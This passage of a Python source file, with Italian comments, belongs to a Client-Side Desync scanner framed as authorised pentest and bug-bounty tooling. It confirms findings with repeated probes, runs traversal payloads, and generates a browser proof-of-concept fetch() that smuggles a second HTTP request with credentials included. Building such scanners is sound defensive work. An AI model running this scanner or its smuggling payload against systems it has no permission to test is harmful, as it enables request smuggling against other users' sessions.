        variant = VARIANTS_BY_NAME.get(result.variant) if result.variant else None
        if variant is None:
            variant = DESYNC_VARIANTS[0]
            logger.debug("variante '%s' non riconosciuta, uso '%s' come fallback",
                         result.variant, variant.name)
        confirmations = 0
        inconclusive = 0
        for i in range(self.confirmations):
            logger.debug("conferma %d/%d", i + 1, self.confirmations)
            attempt = self.probe.probe_variant(result.endpoint, variant)
            if attempt.vulnerable:
                confirmations += 1
            elif attempt.inconclusive:
                inconclusive += 1
            time.sleep(1)
        conclusive_attempts = self.confirmations - inconclusive
        confidence = (confirmations / conclusive_attempts * 100) if conclusive_attempts else 0.0
        result.confidence = confidence
        if inconclusive:
            result.details = (
                f"{result.details or ''} [conferme: {confirmations}/{conclusive_attempts} "
                f"conclusive, {inconclusive} inconcludenti per timeout/errori di rete "
                f"escluse dal calcolo]"
            )
        logger.info(
            "%d/%d conferme conclusive (confidenza %.1f%%)%s",
            confirmations, conclusive_attempts, confidence,
            f" — {inconclusive} tentativi inconcludenti esclusi" if inconclusive else "",
        )
        return result

    # -- PoC ----------------------------------------------------------------- #

    def generate_browser_poc(self, endpoint: str, variant_name: str | None = None) -> str:
        test_id = random_id(8)
        variant = VARIANTS_BY_NAME.get(variant_name) if variant_name else None
        if variant is not None and not variant.browser_exploitable:
            caveat = (
                f"// NOTA: la variante confermata e' '{variant.name}' ({variant.description}),\n"
                "// che si basa su header (Transfer-Encoding/Content-Length duplicati o\n"
                "// malformati) che un browser NON permette a JavaScript di impostare via\n"
                "// fetch/XHR (sono 'forbidden header name'). Questo PoC riproduce invece la\n"
                "// variante 'cl_short', l'unica genuinamente innescabile da un browser reale:\n"
                "// va verificato a parte se esiste un componente di rete (proxy/CDN) che\n"
                "// genera per conto del client un framing equivalente a quello rilevato.\n"
            )
        else:
            caveat = ""
        return f"""{caveat}// Proof of concept Client-Side Desync
// Da eseguire nella console del browser, da un'origine diversa (serve HTTPS)
fetch('{self.target_url}{endpoint}', {{
    method: 'POST',
    body: 'test=1GET /404-browser-{test_id} HTTP/1.1\\r\\nHost: {self.host}\\r\\nFoo: x\\r\\n\\r\\n',
    headers: {{'Content-Type': 'text/plain'}},
    mode: 'no-cors',
    credentials: 'include'
}}).then(() => {{
    location = '{self.target_url}/';
}});
// Se vulnerabile, la pagina mostrerà un 404 con id: {test_id}
"""

    # -- scan completo --------------------------------------------------------- #

    def run_full_scan(self, static_endpoints: list[str], redirect_candidates: list[str],
                       traversal_payloads: list[str], skip_confirm: bool = False) -> dict:
        logger.info("=" * 70)
        logger.info("CLIENT-SIDE DESYNC (CSD) SCANNER — target: %s", self.target_url)
        logger.info("=" * 70)

        if not self.test_basic_connectivity():
            return {"reachable": False, "target": self.target_url}

        if self.enable_crawl:
            public_endpoints, hidden_candidates = self.crawl_target()
            static_endpoints = sorted(set(static_endpoints) | set(public_endpoints))
            redirect_candidates = sorted(set(redirect_candidates) | set(hidden_candidates))

        vuln_static, pot_static = self.test_static_file_endpoints(static_endpoints)
        vuln_redirect, pot_redirect = self.test_redirect_endpoints(redirect_candidates)
        vuln_error = self.test_error_triggering_payloads(traversal_payloads)

        all_vulnerable = vuln_static + vuln_redirect + vuln_error
        all_potential = pot_static + pot_redirect

        if skip_confirm:
            confirmed = all_vulnerable
        else:
            confirmed = []
            for vuln in all_vulnerable:
                confirmed_result = self.confirm(vuln)
                if (confirmed_result.confidence is not None
                        and confirmed_result.confidence >= self.confidence_threshold):
                    confirmed.append(confirmed_result)

        logger.info("=" * 70)
        logger.info("RISULTATI FINALI")
        logger.info("=" * 70)
        if confirmed:
            logger.warning("Vulnerabilità Client-Side Desync CONFERMATE:")
            for v in confirmed:
                logger.warning("  - %s [variante: %s] (tempo di risposta %.2fs)",
                               v.endpoint, v.variant, v.response_time or 0)
            logger.info("Esempio di PoC browser per %s:\n%s", confirmed[0].endpoint,
                        self.generate_browser_poc(confirmed[0].endpoint, confirmed[0].variant))
        elif all_potential:
            logger.info("Indicatori potenziali trovati ma non confermati:")
            for p in all_potential:
                logger.info("  - %s: %s", p.endpoint, p.reason)
        else:
            logger.info("Nessuna vulnerabilità di client-side desync rilevata")

        return {
            "reachable": True,
            "target": self.target_url,
            "scanned_at": datetime.now(timezone.utc).isoformat(),
            "confirmed_vulnerabilities": [asdict(r) for r in confirmed],
            "potential_indicators": [asdict(r) for r in all_potential],
        }


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #

def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Scanner di vulnerabilità Client-Side Desync (CSD)",
        epilog="Basato sulla ricerca PortSwigger. Usare solo su target autorizzati.\n"
               "Exit code: 0 nessuna vulnerabilità confermata, 1 vulnerabilità confermata, "
               "2 interrotto dall'utente, 3 errore (target non raggiungibile o input non valido).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("target", help="URL target (es. https://example.com)")
    parser.add_argument("--timeout", type=float, default=10.0, help="timeout per richiesta in secondi")
    parser.add_argument("--concurrency", type=int, default=5, help="richieste concorrenti")
    parser.add_argument("--confirmations", type=int, default=5,
                         help="numero di test di conferma per vulnerabilità")
    parser.add_argument("--confidence-threshold", type=float, default=60.0,
                         help="percentuale minima di conferme per considerare confermata la vulnerabilità")
    parser.add_argument("--delay", type=float, default=0.0, help="pausa (s) tra una richiesta e l'altra")
    parser.add_argument("--endpoints-file", type=str, default=None,
                         help="file con un endpoint statico per riga, al posto della lista predefinita")
    parser.add_argument("--redirect-candidates-file", type=str, default=None,
                         help="file con un endpoint candidato a redirect per riga, al posto della lista predefinita")
    parser.add_argument("--traversal-payloads-file", type=str, default=None,
                         help="file con un payload di path traversal per riga, al posto della lista predefinita")
    parser.add_argument("--crawl", action="store_true",
                         help="scopri endpoint reali con un crawl leggero + robots.txt/sitemap.xml, "
                              "in aggiunta alle liste predefinite/da file")
    parser.add_argument("--crawl-depth", type=int, default=2, help="profondità massima del crawl (default: 2)")
    parser.add_argument("--max-crawl-pages", type=int, default=50,
                         help="numero massimo di pagine da visitare durante il crawl (default: 50)")
    parser.add_argument("--skip-confirm", action="store_true", help="salta la fase di conferma")
    parser.add_argument("--insecure", "-k", action="store_true", help="non verificare il certificato TLS")
    parser.add_argument("--json-report", type=str, default=None, help="percorso dove salvare il report in JSON")
    parser.add_argument("-v", "--verbose", action="store_true", help="log più dettagliato")
    return parser.parse_args(argv)


def load_endpoints(path: str) -> list[str]:
    with open(path, encoding="utf-8") as fh:
        return [line.strip() for line in fh if line.strip() and not line.startswith("#")]


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    logging.basicConfig(level=logging.DEBUG if args.verbose else logging.INFO, format="%(message)s")

    if not args.target.startswith(("http://", "https://")):
        logger.error("Specificare un URL completo con http:// o https://")
        return 3

    logger.warning("Questo strumento è solo per test di bug bounty/pentest autorizzati!")
    logger.warning("Le richieste vengono inviate su HTTP/1.1 raw: assicurati di avere il permesso "
                    "di testare il target.")

    static_endpoints = load_endpoints(args.endpoints_file) if args.endpoints_file else DEFAULT_STATIC_ENDPOINTS
    redirect_candidates = (load_endpoints(args.redirect_candidates_file)
                           if args.redirect_candidates_file else DEFAULT_REDIRECT_CANDIDATES)
    traversal_payloads = (load_endpoints(args.traversal_payloads_file)
                          if args.traversal_payloads_file else DEFAULT_TRAVERSAL_PAYLOADS)

    try:
        scanner = DesyncScanner(
            args.target, timeout=args.timeout, concurrency=args.concurrency,
            verify_tls=not args.insecure, confirmations=args.confirmations,
            confidence_threshold=args.confidence_threshold, delay=args.delay,
            enable_crawl=args.crawl, crawl_depth=args.crawl_depth,
            max_crawl_pages=args.max_crawl_pages,
        )
    except ValueError as exc:
        logger.error(str(exc))
        return 3

    report = scanner.run_full_scan(static_endpoints, redirect_candidates,
                                    traversal_payloads, skip_confirm=args.skip_confirm)

    if args.json_report:
        with open(args.json_report, "w", encoding="utf-8") as fh:
            json.dump(report, fh, indent=2, ensure_ascii=False, default=str)
        logger.info("Report JSON salvato in %s", args.json_report)

    if not report.get("reachable", False):
        return 3
    return 1 if report.get("confirmed_vulnerabilities") else 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        logger.info("Scan interrotta dall'utente.")
        sys.exit(2)
